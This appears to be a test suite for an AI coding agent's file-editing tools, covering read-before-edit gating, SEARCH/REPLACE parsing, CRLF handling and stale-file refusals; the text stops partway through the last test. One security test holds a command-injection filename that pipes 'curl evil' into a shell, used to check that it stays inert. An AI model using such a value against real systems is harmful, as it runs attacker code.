import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import * as fs from 'node:fs/promises';
import * as os from 'node:os';
import * as path from 'node:path';
import { readFileTool, writeToFileTool, replaceInFileTool, buildEslintInvocation, parseSearchReplace, diagnoseSearchReplace, nearestRegion, describeMatchFailures, neighboursOf, isDoubleEscapedReplace } from './file-ops';
import { FileStateTracker } from '../agent/file-state-tracker';
import type { ToolContext } from './types';

/**
 * Covers the read-before-edit invariant (write_to_file / replace_in_file /
 * multi_edit_file) and the full multi_edit_file behavior matrix. Uses a real
 * tmpdir per test so the fs roundtrip is exercised; no fs mocks.
 */

let tmpRoot: string;

beforeEach(async () => {
  tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'vellum-file-ops-'));
});

afterEach(async () => {
  await fs.rm(tmpRoot, { recursive: true, force: true });
});

function makeWorkspace(): import('../workspace/service').WorkspaceService {
  return {
    getRoot: () => tmpRoot,
    resolvePath: (p: string) => (path.isAbsolute(p) ? p : path.join(tmpRoot, p)),
    // read_file goes through the read-only resolver (it also serves the
    // managed //tool-output mount); inside tmpRoot the two agree.
    resolveReadPath: (p: string) => (path.isAbsolute(p) ? p : path.join(tmpRoot, p)),
    // Mirrors the real service: everything under tmpRoot is 'inside'.
    resolveWriteTarget: (p: string) => ({
      abs: path.isAbsolute(p) ? p : path.join(tmpRoot, p),
      scope: 'inside' as const,
    }),
    writeResolved: (t: { abs: string }, c: string) => fs.writeFile(t.abs, c, 'utf-8'),
    readFile: (p: string) => fs.readFile(path.isAbsolute(p) ? p : path.join(tmpRoot, p), 'utf-8'),
    writeFile: (p: string, c: string) =>
      fs.writeFile(path.isAbsolute(p) ? p : path.join(tmpRoot, p), c, 'utf-8'),
    searchFiles: async () => [],
  } as unknown as import('../workspace/service').WorkspaceService;
}

function makeCtx(opts: {
  tracker?: FileStateTracker;
  /** `edit` is the third answer the diff queue can give: the user changed the
   *  proposal before applying it. It has its own write path and its own
   *  tracker record, and nothing exercised it — a mutation sweep found the
   *  two branches had drifted because only one was ever run. */
  approval?: 'apply' | 'reject' | 'edit';
  /** What the user's edit produced, when `approval` is `edit`. */
  edited?: string;
} = {}): ToolContext {
  const tracker = opts.tracker ?? new FileStateTracker();
  const approval = opts.approval ?? 'apply';
  return {
    workspace: makeWorkspace(),
    signal: new AbortController().signal,
    mainWindow: null,
    fileStateTracker: tracker,
    requestDiffApproval: vi.fn(async (payload) => ({
      id: 'd',
      decision: approval,
      ...(approval === 'apply' ? { edited: payload.proposed } : {}),
      ...(approval === 'edit' ? { edited: opts.edited ?? payload.proposed } : {}),
    })),
    terminal: { run: vi.fn(async () => ({ id: 't', code: 0, output: '' })) },
  } as unknown as ToolContext;
}

describe('read-before-edit invariant', () => {
  it('write_to_file: create on a fresh path is allowed without prior read', async () => {
    const ctx = makeCtx();
    const result = await writeToFileTool.execute(
      { path: 'new.ts', content: 'export const x = 1;\n' },
      ctx,
    );
    expect(result.isError).toBeUndefined();
    const written = await fs.readFile(path.join(tmpRoot, 'new.ts'), 'utf-8');
    expect(written).toBe('export const x = 1;\n');
  });

  it('write_to_file: overwrite without prior read is blocked, and hands back the file', async () => {
    // The refusal used to only name the file, which cost three turns for one
    // edit: refusal, read_file, write. It now returns the content and marks it
    // read, so the retry can be the write itself.
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'old content\n', 'utf-8');
    const ctx = makeCtx({ tracker: new FileStateTracker() });
    const result = await writeToFileTool.execute(
      { path: 'a.ts', content: 'NEW\n' },
      ctx,
    );
    expect(result.isError).toBe(true);
    expect(result.content).toContain('old content');
    // File must remain unchanged — the invariant still holds.
    expect(await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8')).toBe('old content\n');
    // …and the retry now succeeds without a separate read_file.
    const retry = await writeToFileTool.execute({ path: 'a.ts', content: 'NEW\n' }, ctx);
    expect(retry.isError).toBeUndefined();
    expect(await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8')).toBe('NEW\n');
  });

  it('write_to_file: a large unread file keeps the plain refusal', async () => {
    // Inlining a big file would spend the context on a call the model is
    // already getting wrong.
    const big = Array.from({ length: 500 }, (_, i) => `line ${i}`).join('\n');
    await fs.writeFile(path.join(tmpRoot, 'big.ts'), big, 'utf-8');
    const ctx = makeCtx({ tracker: new FileStateTracker() });
    const result = await writeToFileTool.execute({ path: 'big.ts', content: 'NEW\n' }, ctx);
    expect(result.isError).toBe(true);
    expect(result.content).not.toContain('line 200');
    expect(result.content).toMatch(/read_file/);
    expect(await fs.readFile(path.join(tmpRoot, 'big.ts'), 'utf-8')).toBe(big);
  });

  it('write_to_file: overwrite after read is allowed', async () => {
    const target = path.join(tmpRoot, 'a.ts');
    await fs.writeFile(target, 'old content\n', 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, 'old content\n');
    const ctx = makeCtx({ tracker });

    const result = await writeToFileTool.execute(
      { path: 'a.ts', content: 'NEW\n' },
      ctx,
    );
    expect(result.isError).toBeUndefined();
    const onDisk = await fs.readFile(target, 'utf-8');
    expect(onDisk).toBe('NEW\n');
  });

  /**
   * Half an edit, reported as the whole of it.
   *
   * `parseSearchReplace` returns the blocks it could read. A diff whose
   * SECOND block was cut therefore parses to ONE, and the tool applied that
   * one and reported success — no error, no note, nothing in the result that
   * mentions the block that never arrived. The model asked for two changes
   * and was told it got them.
   *
   * The same cut inside the FIRST block parses to nothing and fails loudly,
   * which is why this hid: it only appears once a diff has a complete block
   * in front of the cut.
   *
   * The answer is the one `replace_in_file` already gives when a block fails
   * to MATCH — refuse the whole call, apply nothing. A block that never
   * finished arriving is not a smaller problem than one that could not be
   * found.
   */
  it('replace_in_file refuses a diff whose second block was cut off', async () => {
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'a\nc\n', 'utf-8');
    const ctx = makeCtx();
    const diff =
      '<<<<<<< SEARCH\na\n=======\nb\n>>>>>>> REPLACE\n' +
      '<<<<<<< SEARCH\nc\n=======';

    // The first call is refused for the read gate, which hands the file back
    // and marks it read — so the second call is the one under test.
    await replaceInFileTool.execute({ path: 'a.ts', diff }, ctx);
    const result = await replaceInFileTool.execute({ path: 'a.ts', diff }, ctx);

    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/never finished|cut-off|stops partway/i);
    // Nothing applied: the first block must not land on its own.
    expect(await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8')).toBe('a\nc\n');
  });

  it('and still applies a complete two-block diff', async () => {
    await fs.writeFile(path.join(tmpRoot, 'b.ts'), 'a\nc\n', 'utf-8');
    const ctx = makeCtx();
    const diff =
      '<<<<<<< SEARCH\na\n=======\nb\n>>>>>>> REPLACE\n' +
      '<<<<<<< SEARCH\nc\n=======\nd\n>>>>>>> REPLACE';

    await replaceInFileTool.execute({ path: 'b.ts', diff }, ctx);
    const result = await replaceInFileTool.execute({ path: 'b.ts', diff }, ctx);

    expect(result.isError).toBeUndefined();
    expect(await fs.readFile(path.join(tmpRoot, 'b.ts'), 'utf-8')).toBe('b\nd\n');
  });

  it('replace_in_file without prior read is blocked', async () => {
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'hello world\n', 'utf-8');
    const ctx = makeCtx();
    const diff = '<<<<<<< SEARCH\nhello\n=======\nciao\n>>>>>>> REPLACE';

    const result = await replaceInFileTool.execute(
      { path: 'a.ts', diff },
      ctx,
    );
    expect(result.isError).toBe(true);
    const onDisk = await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8');
    expect(onDisk).toBe('hello world\n');
  });

  /**
   * The refusal named the file and sent the model to go and fetch it.
   *
   * `write_to_file`'s refusal has handed the content back since the day it
   * was measured — 40% of its calls in one workspace were an overwrite of a
   * file the model believed it was creating — and that collapsed three turns
   * into two. The edit path never got the same treatment, and it is the tool
   * that fails most on this machine: 81 calls, 9 faults, 11%. Compaction
   * makes the state routine rather than exotic — the compactor forgets the
   * read whose body it clipped, and the next edit is refused for a file the
   * model did read.
   */
  it('replace_in_file hands a small file back with the refusal', async () => {
    await fs.writeFile(path.join(tmpRoot, 'a.ts'), 'hello world\nsecond line\n', 'utf-8');
    const ctx = makeCtx();

    const result = await replaceInFileTool.execute(
      { path: 'a.ts', diff: '<<<<<<< SEARCH\nhello\n=======\nciao\n>>>>>>> REPLACE' },
      ctx,
    );

    expect(result.isError).toBe(true);
    expect(result.errorKind).toBe('refusal');
    expect(result.content).toContain('hello world');
    expect(result.content).toContain('second line');
    expect(await fs.readFile(path.join(tmpRoot, 'a.ts'), 'utf-8')).toBe('hello world\nsecond line\n');

    // It now counts as read, so the re-issue goes through instead of being
    // refused a second time for the same reason.
    const retry = await replaceInFileTool.execute(
      { path: 'a.ts', diff: '<<<<<<< SEARCH\nhello\n=======\nciao\n>>>>>>> REPLACE' },
      ctx,
    );
    expect(retry.isError).toBeUndefined();
  });

  it('points a large-file refusal at the lines the SEARCH names', async () => {
    const lines = Array.from({ length: 900 }, (_, i) => `line ${i + 1}`);
    lines[600] = 'const needle = 1;';
    await fs.writeFile(path.join(tmpRoot, 'big.ts'), lines.join('\n'), 'utf-8');
    const ctx = makeCtx();

    const result = await replaceInFileTool.execute(
      { path: 'big.ts', diff: '<<<<<<< SEARCH\nconst needle = 1;\n=======\nconst needle = 2;\n>>>>>>> REPLACE' },
      ctx,
    );

    expect(result.isError).toBe(true);
    // The window around the SEARCH text, not all 900 lines.
    expect(result.content).toContain('const needle = 1;');
    expect(result.content).toContain('601');
    expect(result.content).not.toContain('line 2\n');
  });

  it('says so when the SEARCH text is nowhere in the file', async () => {
    const lines = Array.from({ length: 900 }, (_, i) => `line ${i + 1}`);
    await fs.writeFile(path.join(tmpRoot, 'big.ts'), lines.join('\n'), 'utf-8');
    const ctx = makeCtx();

    const result = await replaceInFileTool.execute(
      { path: 'big.ts', diff: '<<<<<<< SEARCH\nconst absent = 1;\n=======\nx\n>>>>>>> REPLACE' },
      ctx,
    );

    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/does not appear/i);
  });
});

/**
 * The CRLF edit path, driven through the tool rather than re-implemented.
 *
 * `eol.test.ts` exercises `normalizeEol` / `detectEol` / `applyEol` standalone
 * and performs the tool's job inline, so nothing checked that the tool still
 * CALLS them. Measured by mutation: delete `applyEol` from the two write
 * sites and every helper test stays green while these fail — the file comes
 * back in the model's \n and a Windows checkout's whole file reads as one
 * changed line to git.
 *
 * Recorded because it was worth finding out: deleting `normalizeEol(onDisk)`
 * does NOT break the multi-line match, though the file's own header implies
 * it would. `findSearchMatch` splits on \n and its trailing-whitespace level
 * strips the stray \r, so the window still matches — one level lower than
 * exact. The normalise is what keeps the match EXACT; the safety net below it
 * is real, and this suite pins the behaviour either way.
 */
describe('replace_in_file against a CRLF file', () => {
  const crlf = (s: string): string => s.replace(/\n/g, '\r\n');
  const body = 'const x = 1;\nconst y = 2;\nconst z = 3;\n';

  async function editCrlfFile(diff: string) {
    const file = path.join(tmpRoot, 'crlf.ts');
    const onDisk = crlf(body);
    await fs.writeFile(file, onDisk, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(file, onDisk);
    const result = await replaceInFileTool.execute({ path: 'crlf.ts', diff }, makeCtx({ tracker }));
    return { result, after: await fs.readFile(file, 'utf-8'), before: onDisk };
  }

  it('matches a MULTI-line SEARCH the raw bytes hide', async () => {
    const { result, after } = await editCrlfFile(
      '<<<<<<< SEARCH\nconst x = 1;\nconst y = 2;\n=======\nconst x = 9;\nconst y = 8;\n>>>>>>> REPLACE'
    );

    expect(result.isError).toBeUndefined();
    expect(after).toContain('const x = 9;');
    expect(after).toContain('const y = 8;');
  });

  it('writes the file back in its own style, with no doubled carriage returns', async () => {
    const { after, before } = await editCrlfFile(
      '<<<<<<< SEARCH\nconst x = 1;\nconst y = 2;\n=======\nconst x = 9;\nconst y = 8;\n>>>>>>> REPLACE'
    );

    expect(after).toContain('\r\n');
    expect(after).not.toContain('\r\r');
    // A lone \n would mean the write left the file in mixed style.
    expect(after.split('\n').length).toBe(after.split('\r\n').length);
    expect(after.split('\r\n').length).toBe(before.split('\r\n').length);
  });

  it('still matches a single-line SEARCH — the case that always worked', async () => {
    const { result, after } = await editCrlfFile(
      '<<<<<<< SEARCH\nconst z = 3;\n=======\nconst z = 7;\n>>>>>>> REPLACE'
    );

    expect(result.isError).toBeUndefined();
    expect(after).toContain('const z = 7;\r\n');
  });
});

describe('buildEslintInvocation (post-write lint)', () => {
  it('runs node on eslint.js with the path as a single literal arg — no shell', () => {
    const { file, args, options } = buildEslintInvocation('/work/src/a.ts', '/work/node_modules/eslint/bin/eslint.js', '/work');
    expect(file).toBe(process.execPath);
    expect(args).toEqual(['/work/node_modules/eslint/bin/eslint.js', '--format', 'json', '/work/src/a.ts']);
    // execFile defaults to shell:false; the builder must never opt into a shell.
    expect((options as { shell?: unknown }).shell).toBeUndefined();
  });

  it('SECURITY: a command-injection-shaped filename stays one inert argv entry', () => {
    const evil = '/work/a$(curl evil|sh).ts';
    const { args } = buildEslintInvocation(evil, '/work/node_modules/eslint/bin/eslint.js', '/work');
    // The malicious name is the last arg verbatim — not split, not interpreted.
    expect(args).toHaveLength(4);
    expect(args[3]).toBe(evil);
  });

  it('CORRECTNESS: forces ELECTRON_RUN_AS_NODE so process.execPath runs eslint.js as Node', () => {
    const { options } = buildEslintInvocation('/work/a.ts', '/work/eslint.js', '/work');
    expect(options.env?.ELECTRON_RUN_AS_NODE).toBe('1');
    // Inherits the rest of the environment rather than replacing it wholesale.
    for (const key of Object.keys(process.env)) {
      if (key === 'ELECTRON_RUN_AS_NODE') continue;
      expect(options.env?.[key]).toBe(process.env[key]);
    }
  });

  it('wires cwd, the abort signal, a timeout, and a maxBuffer', () => {
    const signal = new AbortController().signal;
    const { options } = buildEslintInvocation('/work/a.ts', '/work/eslint.js', '/work', signal);
    expect(options.cwd).toBe('/work');
    expect(options.signal).toBe(signal);
    expect(options.timeout).toBeGreaterThan(0);
    expect(options.maxBuffer).toBeGreaterThan(0);
  });
});


describe('write_to_file without a workspace folder', () => {
  it('writes to the resolved scratch target instead of failing on resolvePath', async () => {
    const scratchDir = path.join(tmpRoot, 'scratch');
    await fs.mkdir(scratchDir, { recursive: true });
    const rootless = {
      getRoot: () => null,
      resolvePath: () => {
        // Exactly what the real service does with no folder bound.
        throw new Error('No workspace folder open.');
      },
      readFile: () => Promise.reject(new Error('No workspace folder open.')),
      resolveWriteTarget: (p: string) => ({
        abs: path.join(scratchDir, p),
        scope: 'scratch' as const,
      }),
      // The real service creates the default working folder and binds it as
      // the workspace; the stub just has to exist and resolve.
      adoptScratchRoot: async () => {
        await fs.mkdir(scratchDir, { recursive: true });
        return scratchDir;
      },
      writeResolved: (t: { abs: string }, c: string) => fs.writeFile(t.abs, c, 'utf-8'),
      searchFiles: async () => [],
    } as unknown as import('../workspace/service').WorkspaceService;

    const ctx = { ...makeCtx(), workspace: rootless };
    const result = await writeToFileTool.execute(
      { path: 'snake.py', content: 'print("hi")\n' },
      ctx,
    );

    expect(result.isError).toBeUndefined();
    expect(await fs.readFile(path.join(scratchDir, 'snake.py'), 'utf-8')).toBe('print("hi")\n');
    // The result names the real location so the user can find the file.
    expect(result.content).toContain(path.join(scratchDir, 'snake.py'));
  });
});

describe('dependency-free syntax gate', () => {
  it('flags a JS file that will not parse', async () => {
    const ctx = makeCtx();
    const r = await writeToFileTool.execute(
      { path: 'broken.js', content: 'function a( { return 1 }\n' },
      ctx,
    );
    expect(r.content).toContain('SYNTAX PROBLEM');
    // The file is still written — the gate reports, it does not block.
    expect(await fs.readFile(path.join(tmpRoot, 'broken.js'), 'utf-8')).toContain('function a(');
  });

  it('stays silent on valid JS, including module syntax', async () => {
    const ctx = makeCtx();
    const plain = await writeToFileTool.execute(
      { path: 'ok.js', content: 'const a = 1;\nconsole.log(a);\n' },
      ctx,
    );
    expect(plain.content).not.toContain('SYNTAX PROBLEM');
    // `import` is invalid in a classic script but valid in the file itself —
    // reporting it would be a false alarm on every ES module written.
    const esm = await writeToFileTool.execute(
      { path: 'mod.js', content: "import x from './x.js';\nexport const y = x;\n" },
      ctx,
    );
    expect(esm.content).not.toContain('SYNTAX PROBLEM');
  });

  it('stays silent on CommonJS: require belongs to the file, not to the parser', async () => {
    const ctx = makeCtx();
    const cjs = await writeToFileTool.execute(
      { path: 'cmd.js', content: "const fs = require('node:fs');\nmodule.exports = { fs };\n" },
      ctx,
    );
    expect(cjs.content).not.toContain('SYNTAX PROBLEM');
  });

  it('flags malformed JSON and unbalanced CSS', async () => {
    const ctx = makeCtx();
    const json = await writeToFileTool.execute(
      { path: 'a.json', content: '{ "a": 1,, }' },
      ctx,
    );
    expect(json.content).toContain('SYNTAX PROBLEM');
    const css = await writeToFileTool.execute(
      { path: 'a.css', content: '.x { color: red;\n.y { color: blue; }\n' },
      ctx,
    );
    expect(css.content).toContain('unbalanced braces');
  });

  it('flags an HTML element that is never closed', async () => {
    const ctx = makeCtx();
    const r = await writeToFileTool.execute(
      { path: 'a.html', content: '<html><body><div><p>hi</p></body></html>' },
      ctx,
    );
    expect(r.content).toContain('SYNTAX PROBLEM');
    const ok = await writeToFileTool.execute(
      { path: 'b.html', content: '<html><body><div><p>hi</p></div></body></html>' },
      ctx,
    );
    expect(ok.content).not.toContain('SYNTAX PROBLEM');
  });
});
/**
 * Measured from a real 32-tool sandbox run: replace_in_file failed 4 of 10
 * calls, and three of those four were the same mistake — `<<<<<<< REPLACE`
 * written where `=======` belongs. The model sent it three times against the
 * same file, because the rejection said "Check the marker syntax" and never
 * showed the syntax.
 */
describe('SEARCH/REPLACE marker tolerance', () => {
  // Verbatim payload from the trace.
  const REAL_FAILURE = [
    '<<<<<<< SEARCH',
    '  "scripts": {',
    '    "test": "node test/store.test.js"',
    '  },',
    '<<<<<<< REPLACE',
    '  "type": "module",',
    '  "scripts": {',
    '    "test": "node test/store.test.js"',
    '  },',
    '>>>>>>> REPLACE',
  ].join('\n');

  it('parses the divider variant a real model actually produced', () => {
    const blocks = parseSearchReplace(REAL_FAILURE);
    expect(blocks).toHaveLength(1);
    expect(blocks[0]!.search).toContain('"scripts"');
    expect(blocks[0]!.replace).toContain('"type": "module"');
  });

  it('still parses the canonical divider', () => {
    const blocks = parseSearchReplace(
      ['<<<<<<< SEARCH', 'old', '=======', 'new', '>>>>>>> REPLACE'].join('\n')
    );
    expect(blocks).toEqual([{ search: 'old', replace: 'new' }]);
  });

  it('tolerates a missing space after the marker run', () => {
    const blocks = parseSearchReplace(
      ['<<<<<<<SEARCH', 'old', '=======', 'new', '>>>>>>>REPLACE'].join('\n')
    );
    expect(blocks).toEqual([{ search: 'old', replace: 'new' }]);
  });

  it('parses several blocks in one diff', () => {
    const blocks = parseSearchReplace(
      [
        '<<<<<<< SEARCH', 'a', '=======', 'A', '>>>>>>> REPLACE',
        '<<<<<<< SEARCH', 'b', '<<<<<<< REPLACE', 'B', '>>>>>>> REPLACE',
      ].join('\n')
    );
    expect(blocks).toEqual([
      { search: 'a', replace: 'A' },
      { search: 'b', replace: 'B' },
    ]);
  });
});

describe('diagnoseSearchReplace', () => {
  it('names the missing divider instead of the category', () => {
    const msg = diagnoseSearchReplace(
      ['<<<<<<< SEARCH', 'old', 'new', '>>>>>>> REPLACE'].join('\n')
    );
    expect(msg).toContain('=======');
    expect(msg).toMatch(/divider/i);
  });

  it('names a missing opener', () => {
    const msg = diagnoseSearchReplace(['old', '=======', 'new', '>>>>>>> REPLACE'].join('\n'));
    expect(msg).toMatch(/opening/i);
  });

  it('names a missing closer', () => {
    const msg = diagnoseSearchReplace(['<<<<<<< SEARCH', 'old', '=======', 'new'].join('\n'));
    expect(msg).toMatch(/closing/i);
  });

  it('says so when there are no markers at all', () => {
    const msg = diagnoseSearchReplace('just some prose');
    expect(msg).toMatch(/no SEARCH\/REPLACE markers/i);
  });

  // The whole point: every rejection carries the shape that would have worked.
  it('always shows the canonical format', () => {
    for (const bad of ['nothing', '<<<<<<< SEARCH\nx', '=======']) {
      const msg = diagnoseSearchReplace(bad);
      expect(msg).toContain('<<<<<<< SEARCH');
      expect(msg).toContain('=======');
      expect(msg).toContain('>>>>>>> REPLACE');
    }
  });
});
/**
 * A SEARCH that fails to match is almost never the wrong file — it is the
 * right region remembered slightly wrong. The rejection used to repeat the
 * failed text and nothing else, so the model retried from the same memory.
 * Now it points at where the file actually differs.
 */
describe('nearestRegion', () => {
  const FILE = [
    "const fs = require('fs');",
    "const path = require('path');",
    '',
    'function load() {',
    '  return JSON.parse(fs.readFileSync(FILE, "utf8"));',
    '}',
  ].join('\n');

  it('finds the line the model was probably looking at', () => {
    // The real failure from the sandbox run: ESM imports remembered, CJS on disk.
    const r = nearestRegion(FILE, "import fs from 'fs';\nimport path from 'path';");
    expect(r).not.toBeNull();
    expect(r!.startLine).toBe(1);
    expect(r!.lines[0]).toBe("const fs = require('fs');");
  });

  it('anchors on the first non-empty SEARCH line', () => {
    const r = nearestRegion(FILE, '\n\n  return JSON.parse(fs.readFileSync(FILE));');
    expect(r).not.toBeNull();
    expect(r!.lines.join('\n')).toContain('readFileSync');
  });

  it('returns null when nothing in the file resembles the block', () => {
    expect(nearestRegion(FILE, 'SELECT * FROM users WHERE id = ?')).toBeNull();
  });

  it('returns null for a blank SEARCH', () => {
    expect(nearestRegion(FILE, '\n  \n')).toBeNull();
  });
});

describe('describeMatchFailures', () => {
  it('shows the closest region with line numbers and says to copy from it', () => {
    const msg = describeMatchFailures(
      [
        {
          search: "import fs from 'fs';",
          nearest: { startLine: 1, lines: ["const fs = require('fs');", "const path = require('path');"], score: 0.6 },
        },
      ],
      1
    );
    expect(msg).toContain('Failed to match 1/1');
    expect(msg).toContain('lines 1-2');
    expect(msg).toContain("1 | const fs = require('fs');");
    expect(msg).toMatch(/copy the SEARCH text/i);
  });

  it('tells the model to re-read when nothing resembles the block', () => {
    const msg = describeMatchFailures([{ search: 'SELECT 1', nearest: null }], 1);
    expect(msg).toMatch(/read_file/);
  });
});

describe('describeMatchFailures — an ambiguous SEARCH', () => {
  it('says nothing was edited and where the SEARCH matched', () => {
    const msg = describeMatchFailures([{ search: '}', nearest: null, ambiguous: [3, 7] }], 1);
    expect(msg).toContain('matches 2 places (lines 3, 7)');
    expect(msg).toContain('nothing was edited');
    expect(msg).toContain('exactly one place');
  });

  it('shows the line that tells two identical copies apart', () => {
    // The eval fixture's shape (2026-09-22): a function body pasted twice,
    // the second copy stray under the previous function's closing brace.
    const file = [
      'export function titleCase(s) {',
      '  return s.replace(/\\w\\S*/g, (w) => w[0].toUpperCase() + w.slice(1).toLowerCase());',
      '}',
      '  return s.replace(/\\w\\S*/g, (w) => w[0].toUpperCase() + w.slice(1).toLowerCase());',
      '}',
      'export function slug(s) {',
    ].join('\n');
    const search = `${file.split('\n')[1]}\n}\n`;
    const neighbours = neighboursOf(file, [2, 4], search);
    expect(neighbours).toEqual([
      {
        above: { line: 1, text: 'export function titleCase(s) {' },
        below: { line: 4, text: '  return s.replace(/\\w\\S*/g, (w) => w[0].toUpperCase() + w.slice(1).toLowerCase());' },
      },
      { above: { line: 3, text: '}' }, below: { line: 6, text: 'export function slug(s) {' } },
    ]);

    const msg = describeMatchFailures([{ search, nearest: null, ambiguous: [2, 4], neighbours }], 1);
    expect(msg).toContain('line 2 │ above: export function titleCase(s) {');
    expect(msg).toContain('below: export function slug(s) {');
    expect(msg).toContain('neighbouring line that differs');
  });

  it('names the file edge rather than inventing a neighbour', () => {
    expect(neighboursOf('a\nb\na', [1, 3], 'a')).toEqual([
      { above: null, below: { line: 2, text: 'b' } },
      { above: { line: 2, text: 'b' }, below: null },
    ]);
  });

  // The eval's `duplicate-block` (2026-09-24): two functions with the same
  // body. The lines next to each copy of `return value;` are the same too, so
  // "add the neighbouring line that differs" pointed at a line that did not
  // exist; the signature four lines up is what tells them apart.
  const twins = [
    'function clampLow(value, min) {', //  1
    '  if (value < min) {', //             2
    '    return min;', //                  3
    '  }', //                              4
    '  return value;', //                  5
    '}', //                                6
    '', //                                 7
    'function floorAt(value, min) {', //   8
    '  if (value < min) {', //             9
    '    return min;', //                 10
    '  }', //                             11
    '  return value;', //                 12
    '}', //                               13
    '', //                                14
    'module.exports = { clampLow, floorAt };', // 15
  ].join('\n');

  it('walks out past identical lines to the first one that differs', () => {
    expect(neighboursOf(twins, [5, 12], '  return value;')).toEqual([
      { above: { line: 1, text: 'function clampLow(value, min) {' }, below: { line: 8, text: 'function floorAt(value, min) {' } },
      { above: { line: 8, text: 'function floorAt(value, min) {' }, below: { line: 15, text: 'module.exports = { clampLow, floorAt };' } },
    ]);
  });

  it('names that line, with its number, and says where to start the SEARCH', () => {
    const neighbours = neighboursOf(twins, [5, 12], '  return value;');
    const msg = describeMatchFailures([{ search: '  return value;', nearest: null, ambiguous: [5, 12], neighbours }], 1);
    expect(msg).toContain('The 3 line(s) above every copy are identical too');
    expect(msg).toContain('4 lines up');
    expect(msg).toContain('line 5 │ line 1: function clampLow(value, min) {');
    expect(msg).toContain('line 12 │ line 8: function floorAt(value, min) {');
    expect(msg).toContain('Send ONE SEARCH block that starts at that line');
    expect(msg).not.toContain('neighbouring line that differs');
  });

  it('does not claim a differing neighbour when the copies never differ within reach', () => {
    // Identical for more than the reach on both sides of both copies.
    const block = Array.from({ length: 100 }, (_, i) => `line ${i}`).join('\n');
    const file = `${block}\nX\n${block}`;
    const neighbours = neighboursOf(file, [51, 152], 'line 50');
    const msg = describeMatchFailures([{ search: 'line 50', nearest: null, ambiguous: [51, 152], neighbours }], 1);
    expect(msg).toContain('Include enough surrounding lines');
    expect(msg).not.toContain('neighbouring line that differs');
  });
});

describe('replace_in_file: a replacement escaped twice', () => {
  const search = 'function sub(a, b) {\n  return a - b;\n}';
  const doubled = "function sub(a, b) {\\n  if (typeof a !== 'number') throw new TypeError('sub');\\n  return a - b;\\n}";

  it('is recognised by shape', () => {
    expect(isDoubleEscapedReplace({ search, replace: doubled })).toBe(true);
    // Real line breaks: the ordinary edit.
    expect(isDoubleEscapedReplace({ search, replace: doubled.replace(/\\n/g, '\n') })).toBe(false);
    // A one-line edit whose code holds '\n' in a string literal.
    expect(isDoubleEscapedReplace({ search: "s.split(',')", replace: "s.split('\\n').join('\\n')" })).toBe(false);
    // Collapsing a block to one line with no escapes at all is a choice, not this.
    expect(isDoubleEscapedReplace({ search, replace: 'const sub = (a, b) => a - b;' })).toBe(false);
  });

  it('is refused before it is written, and the file is untouched', async () => {
    const target = path.join(tmpRoot, 'math.js');
    await fs.writeFile(target, `${search}\n`, 'utf-8');
    const tracker = new FileStateTracker();
    tracker.recordRead(target, `${search}\n`);
    const result = await replaceInFileTool.execute(
      { path: 'math.js', edits: [{ search, replace: doubled }] },
      makeCtx({ tracker })
    );
    expect(result.isError).toBe(true);
    expect(result.content).toMatch(/escaped twice/);
    expect(await fs.readFile(target, 'utf-8')).toBe(`${search}\n`);
  });
});

describe('write_to_file: a file that moved under the model', () => {
  /**
   * The gap `hasBeenRead` never covered.
   *
   * It asks whether the model has EVER seen this file. Nothing asked whether
   * what it saw is still on disk. So: the agent reads app.ts, the user edits it
   * in their editor, the agent writes the whole file from the content it was
   * given, and the user's edit is gone — silently, because the app's default
   * mode is `bypass-permissions`, where no diff preview ever opens.
   *
   * `replace_in_file` was never exposed to this: its SEARCH blocks match
   * against the bytes on disk, so a changed file fails to match and says so. A
   * whole-file write has nothing to match.
   */
  it('refuses the overwrite and hands back what is actually there', async () => {
    const file = path.join(tmpRoot, 'app.ts');
    await fs.writeFile(file, 'export const a = 1;\n', 'utf-8');
    const tracker = new FileStateTracker();
    const ctx = makeCtx({ tracker });

    // The agent reads it.
    tracker.recordRead(file, 'export const a = 1;\n');
    // Somebody else edits it.
    await fs.writeFile(file, 'export const a = 1;\nexport const mine = 2;\n', 'utf-8');

    const result = await writeToFileTool.execute(
      { path: 'app.ts', content: 'export const a = 99;\n' },
      ctx,
    );

    expect(result.isError).toBe(true);
    expect(result.errorKind).toBe('refusal');
    expect(result.content).toContain('changed on disk after you read it');
    // The edit survives.
    expect(await fs.readFile(file, 'utf-8')).toBe(
      'export const a = 1;\nexport const mine = 2;\n'
    );
    // And the model is handed the real content, so the retry can merge.
    expect(result.content).toContain('export const mine = 2;');
  });

  /**
   * And it says one thing, not two opposite things.
   *
   * `refuseOverwrite` serves both overwrite refusals and hard-coded the middle
   * sentence, so the changed-on-disk case read, in one line: `"app.ts" changed
   * on disk after you read it, so the write was refused — nothing on disk
   * changed.` The model is told the fact it needs and its negation together.
   * The instruction was the other caller's too — "re-issue the write with the
   * full intended content" — which on a file somebody else just edited throws
   * that edit away, the exact thing this gate exists to prevent, and the test
   * above already says the retry is meant to MERGE.
   */
  it('does not also claim nothing changed, and says to merge', async () => {
    const file = path.join(tmpRoot, 'app.ts');
    await fs.writeFile(file, 'one\n', 'utf-8');
    const tracker = new FileStateTracker();
    const ctx = makeCtx({ tracker });
    tracker.recordRead(file, 'one\n');
    await fs.writeFile(file, 'theirs\n', 'utf-8');

    const res = await writeToFileTool.execute({ path: 'app.ts', content: 'mine\n' }, ctx);

    expect(res.content).toContain('changed on disk after you read it');
    expect(res.content, 'the refusal contradicts itself').not.toContain(
      'nothing on disk changed',
    );
    expect(res.content).toMatch(/merge/i);
  });

  it('still tells the UNREAD case that nothing changed, which is true there', async () => {
    // The same function, the other caller: the file exists, nobody touched it,
    // and the content below IS what the model was about to destroy.
    const file = path.join(tmpRoot, 'fresh.ts');
    await fs.writeFile(file, 'one\n', 'utf-8');

    const res = await writeToFileTool.execute(
      { path: 'fresh.ts', content: 'mine\n' },
      makeCtx({ tracker: new FileStateTracker() }),
    );

    expect(res.content).toContain('you had not read it');
    expect(res.content).toContain('nothing on disk changed');
